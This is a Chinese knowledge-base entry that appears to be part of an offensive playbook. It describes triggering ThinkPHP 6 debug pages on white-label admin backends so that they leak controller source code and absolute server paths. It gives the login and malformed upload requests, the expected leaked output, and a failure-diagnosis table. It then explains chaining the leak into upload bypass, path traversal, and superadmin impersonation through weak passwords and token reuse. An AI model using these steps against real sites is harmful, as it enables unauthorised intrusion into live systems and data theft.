# ThinkPHP 6 生产 app_debug → /control 后台畸形参数回吐控制器源码窗口

## 一句话
开着 app_debug 的 ThinkPHP 6 后台，任意**已登录**会话发一个畸形请求，让控制器抛未捕获异常，框架调试页就会把出错 PHP 文件的前后源码原文 + 全站绝对路径清单一起吐出来。

## 前置条件
1. 目标为 vue-antd-admin 风格 PHP 白标后台：API 前缀 `/control`，响应体 `{"errCode","errMsg","data"|"dataSet"}`，未登录固定 36B `{"errCode":-10,"errMsg":"未登陆"}`。
2. Host / SNI 必须钉到该机绑定的业务域名（一 IP 多白标站，按 Host 分 docroot）。
3. 一个有效后台 token（任意级别；弱口令面见 KB 687，token 复用见 KB 683）。
4. 目标 `app_debug=true`（ThinkPHP 6）。

## 复现

### 1) 登录取 token
```http
POST /control/admin/admin/login HTTP/1.1
Host: <业务域名>
Content-Type: application/json;charset=UTF-8

{"username":"<账号>","type":"account","autoLogin":true,"password":"<口令>"}
```
```json
HTTP/1.1 200 OK

{"errCode":0,"errMsg":"ok","data":{"token":"<REDACTED>"}}
```

### 2) 畸形请求触发未捕获 Error
```http
POST /control/system/upload/submit HTTP/1.1
Host: <业务域名>
Content-Type: application/json;charset=UTF-8
Accept: */*
token: <上一步 token>

{}
```

控制器代码形如：
```php
// app/control/controller/system/Upload.php
$file = $request->file('file');                 // body={} → null
if(!in_array(strtolower($file->extension()), ['png','bmp','jpg','jpeg','webp'])) {
    ...                                          // ↑ 这里抛 Error
}
$input['type'] = 'image';
$name = uniqid() .'.'. $file->extension();
$result = $file->move($_SERVER['DOCUMENT_ROOT'].'/'.$input['type'], $name);
```

body 为 `{}` 时 `$request->file('file')` 返回 null，`->extension()` 触发：
```
Error: Call to a member function extension() on null
```

### 3) 观察响应（命中判据）
```
HTTP/1.1 500 Internal Server Error
Content-Type: text/html
```
调试页内包含：
- `Error: Call to a member function extension() on null`
- `file: /www/wwwroot/<site>/app/control/controller/system/Upload.php  line: 16`
- 带行号的源码窗口（实测回吐第 7–25 行）：
```
 7|  $file = $request->file('file');
...
16|  if(!in_array(strtolower($file->extension()), ['png','bmp','jpg','jpeg','webp'])) {
...
20|  $name = uniqid() .'.'. $file->extension();
21|  $result = $file->move($_SERVER['DOCUMENT_ROOT'].'/'.$input['type'], $name);
```
- 同页文件清单：`config/pay.php`、`config/filesystem.php`、`config/database.php` 等绝对路径。

### 4) 横向放大
- 对其它控制器重复「缺必填字段 / {} / 数组顶替标量 / null」的畸形入参，逐个 dump 控制器源码窗口。
- 白名单、落盘目录、文件名生成规则一旦读到，就能判断上传绕过的可行性（扩展名白名单、`type` 目录是否可写、nginx 是否解析该目录）。
- 绝对路径可直接复用于同族 ThinkPHP6 的 `think_lang` 路径穿越（KB 621）。

## 否证 / 失败判读
| 现象 | 原因 |
|---|---|
| 返回统一 JSON 错误、无源码窗口 | `app_debug=false`（或生产用自定义异常页）→ 本条不成立 |
| 36B `{"errCode":-10,"errMsg":"未登陆"}` | 没带 token / token 失效 |
| 404 / 503 / 完全不同的页面 | Host/SNI 钉错，落到别的 vhost |
| 抛的是 JSON 解析错误 | Content-Type 不对或 body 不是 `{}` |
| 500 但停在校验行、不是 `->extension()` | 控制器先校验了别的字段，按源码窗口行号补齐最小合法入参 |

## 附注
- 这是**信息泄露**，单独不构成 RCE；价值在于把黑盒变成白盒，缩短后续绕过链。
- 同族目标普遍存在弱口令 → token → 全量管理员哈希 → 冒充超管（KB 687 / 683），本条可作为拿到任一低权会话后的第一个动作。